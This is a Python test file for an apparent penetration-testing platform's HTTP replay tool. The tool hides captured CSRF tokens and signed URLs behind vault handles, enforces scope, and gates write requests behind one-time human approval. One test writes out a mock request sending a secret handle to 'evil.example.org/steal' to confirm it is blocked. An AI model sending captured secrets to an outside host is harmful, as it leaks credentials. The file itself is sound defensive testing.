"""Stateful multi-step HTTP testing via opaque vault handles.

Covers:
- in-memory vault isolation / TTL / scrubbing;
- response capture -> opaque handle -> pre-send interpolation;
- fail-closed scope checks and signed-URL host binding;
- write gate: block -> probe -> one-time human approval.
"""

from __future__ import annotations

import asyncio
import json
import time
from pathlib import Path
from typing import Any

from starlette.testclient import TestClient

from logspecter.platform.db import PlatformDB
from logspecter.platform.server import create_app
from logspecter.platform.tools import ToolRunner
from logspecter.platform.tools_ext import http_replay as hr_mod
from logspecter.platform.tools_ext.http_replay import load_httpx
from logspecter.platform.vault import APPROVALS, SecretVault

CSRF_SECRET = "CSRF-SECRET-7f3c9"
SIGN_SECRET = "SIGSECRET-4a8e1"


def _runner(tmp_path: Path, name: str) -> tuple[PlatformDB, ToolRunner]:
    db = PlatformDB(tmp_path / f"{name}.db")
    return db, ToolRunner(db, tmp_path / f"{name}-ws")


def _engagement(db: PlatformDB, targets: list[str]) -> str:
    eng = db.create_engagement(
        name="Stateful", objective="stateful test", target_paths=targets
    )
    return eng["id"]


def test_vault_handle_isolation_scrub_and_expiry() -> None:
    vault = SecretVault(default_ttl=600)
    a = vault.put("eng-a", "csrf", "VALUE-A", kind="csrf")
    b = vault.put("eng-b", "csrf", "VALUE-B", kind="csrf")
    assert a is not None and b is not None
    assert a["handle"] != b["handle"]
    assert vault.resolve("eng-a", a["handle"]).value == "VALUE-A"  # type: ignore[union-attr]
    assert vault.resolve("eng-b", a["handle"]) is None
    assert vault.scrub_text("eng-a", "x VALUE-A y") == f"x {a['handle']} y"
    # 过期清理
    entry = vault.resolve("eng-a", a["handle"])
    assert entry is not None
    entry.expires_at = time.time() - 1
    assert vault.resolve("eng-a", a["handle"]) is None
    assert vault.list_handles("eng-a") == []
    # 插值 / 缺失句柄
    token = vault.put("eng-a", "token", "TOKEN-1", kind="csrf")
    assert token is not None
    text, used, err = vault.interpolate("eng-a", f"X: {token['handle']}")
    assert err is None and text == "X: TOKEN-1" and used
    _, _, missing = vault.interpolate("eng-a", "{{vault:missing_01}}")
    assert missing is not None


def test_http_replay_capture_interpolate_and_no_secret_leak(tmp_path, monkeypatch) -> None:
    httpx_mod = load_httpx()
    seen: list[dict[str, Any]] = []

    def handler(request: Any) -> Any:
        seen.append(
            {
                "method": request.method,
                "url": str(request.url),
                "csrf": request.headers.get("x-csrf-token"),
                "body": request.content.decode("utf-8", "replace"),
            }
        )
        if request.url.path == "/login":
            return httpx_mod.Response(200, json={"csrf_token": CSRF_SECRET, "next": "/app"})
        if request.url.path == "/submit":
            return httpx_mod.Response(
                200,
                json={
                    "ok": True,
                    "echo": request.headers.get("x-csrf-token"),
                    "body": request.content.decode("utf-8", "replace"),
                },
            )
        return httpx_mod.Response(404, text="nf")

    transport = httpx_mod.MockTransport(handler)
    monkeypatch.setattr(
        hr_mod.HttpReplayTool,
        "_build_client",
        lambda self, *, timeout, follow_redirects: httpx_mod.AsyncClient(
            transport=transport, follow_redirects=follow_redirects
        ),
    )
    db, runner = _runner(tmp_path, "stateful")
    try:
        eid = _engagement(db, ["https://app.example.com"])
        first = asyncio.run(
            runner.execute(
                "http_replay",
                {
                    "url": "https://app.example.com/login",
                    "vault_capture": {
                        "csrf": {"from": "body_json", "path": "csrf_token", "kind": "csrf"}
                    },
                },
                engagement_id=eid,
            )
        )
        assert first["status"] == "success"
        handles = first.get("vault_handles") or []
        assert len(handles) == 1
        handle = handles[0]["handle"]
        assert handle.startswith("{{vault:csrf")
        assert CSRF_SECRET not in json.dumps(first, ensure_ascii=False)

        second = asyncio.run(
            runner.execute(
                "http_replay",
                {
                    "url": "https://app.example.com/submit",
                    "method": "POST",
                    "headers": {"X-CSRF-Token": handle},
                    "body": '{"action":"safe-check"}',
                },
                engagement_id=eid,
            )
        )
        assert second["status"] == "success"
        submit_call = next(c for c in seen if c["url"].endswith("/submit"))
        assert submit_call["csrf"] == CSRF_SECRET  # 真实值只在发包瞬间出现
        assert CSRF_SECRET not in json.dumps(second, ensure_ascii=False)
        # 响应回显也被替换成句柄
        assert handle in json.dumps(second, ensure_ascii=False)
    finally:
        runner.shutdown()
        db.close()


def test_http_replay_scope_fail_closed_and_signed_url_host_binding(
    tmp_path, monkeypatch
) -> None:
    httpx_mod = load_httpx()
    calls: list[str] = []

    def handler(request: Any) -> Any:
        calls.append(str(request.url))
        if request.url.path == "/upload":
            return httpx_mod.Response(
                200,
                headers={
                    "Location": (
                        "https://bucket.example.net/put?X-Amz-Signature="
                        f"{SIGN_SECRET}&X-Amz-Expires=300"
                    )
                },
                text="ok",
            )
        return httpx_mod.Response(200, text="uploaded")

    transport = httpx_mod.MockTransport(handler)
    monkeypatch.setattr(
        hr_mod.HttpReplayTool,
        "_build_client",
        lambda self, *, timeout, follow_redirects: httpx_mod.AsyncClient(
            transport=transport, follow_redirects=follow_redirects
        ),
    )
    db, runner = _runner(tmp_path, "scope")
    try:
        eid = _engagement(db, ["https://app.example.com"])
        captured = asyncio.run(
            runner.execute(
                "http_replay",
                {
                    "url": "https://app.example.com/upload",
                    "vault_capture": {
                        "upload": {"from": "header", "name": "Location", "kind": "signed_url"}
                    },
                },
                engagement_id=eid,
            )
        )
        handle = captured["vault_handles"][0]["handle"]
        assert captured["vault_handles"][0]["host"] == "bucket.example.net"
        assert SIGN_SECRET not in json.dumps(captured, ensure_ascii=False)

        # 把句柄发到外部域：任务 Scope 闸门必须先拦截（不依赖 Vault 后置检查）
        blocked = asyncio.run(
            runner.execute(
                "http_replay",
                {
                    "url": "https://evil.example.org/steal",
                    "headers": {"X-Upload": handle},
                },
                engagement_id=eid,
            )
        )
        assert blocked["status"] == "blocked_by_policy"
        assert blocked["blocked_by_policy"] is True

        body = '{"probe":"1"}'
        # 默认 block：写操作不发包
        blocked_write = asyncio.run(
            runner.execute(
                "http_replay",
                {"url": handle, "method": "PUT", "body": body},
                engagement_id=eid,
            )
        )
        assert blocked_write["status"] == "approval_required"
        assert not any("bucket.example.net" in c for c in calls)

        # probe：<=64 字节，允许发一次小探针
        probe = asyncio.run(
            runner.execute(
                "http_replay",
                {
                    "url": handle,
                    "method": "PUT",
                    "body": "probe",
                    "write_mode": "probe",
                },
                engagement_id=eid,
            )
        )
        assert probe["status"] == "success"
        assert probe["responses"][0].get("write_probe") is True
        assert any("bucket.example.net" in c and SIGN_SECRET in c for c in calls)
        assert SIGN_SECRET not in json.dumps(probe, ensure_ascii=False)

        # allow 必须携带一次性审批 token
        approval = APPROVALS.issue(
            engagement_id=eid, method="PUT", target=handle, ttl=120
        )
        allowed = asyncio.run(
            runner.execute(
                "http_replay",
                {
                    "url": handle,
                    "method": "PUT",
                    "body": body,
                    "write_mode": "allow",
                    "approval_token": approval["approval_token"],
                },
                engagement_id=eid,
            )
        )
        assert allowed["status"] == "success"
        # token 一次性
        reused = asyncio.run(
            runner.execute(
                "http_replay",
                {
                    "url": handle,
                    "method": "PUT",
                    "body": body,
                    "write_mode": "allow",
                    "approval_token": approval["approval_token"],
                },
                engagement_id=eid,
            )
        )
        assert reused["status"] == "approval_required"
    finally:
        runner.shutdown()
        db.close()


def test_write_approval_api_issues_one_time_token(tmp_path: Path) -> None:
    app = create_app(tmp_path / "approval-api.db")
    with TestClient(app) as client:
        eng = app.state.db.create_engagement(
            name="Approval", objective="t", target_paths=["https://app.example.com"]
        )
        resp = client.post(
            f"/api/engagements/{eng['id']}/write-approvals",
            json={
                "method": "PUT",
                "target": "{{vault:upload_01}}",
                "ttl": 120,
            },
        )
        assert resp.status_code == 201, resp.text
        body = resp.json()
        assert body["status"] == "ok"
        assert body["approval_token"]
        assert body["method"] == "PUT"
        assert body["target"] == "{{vault:upload_01}}"
        assert body["one_time"] is True
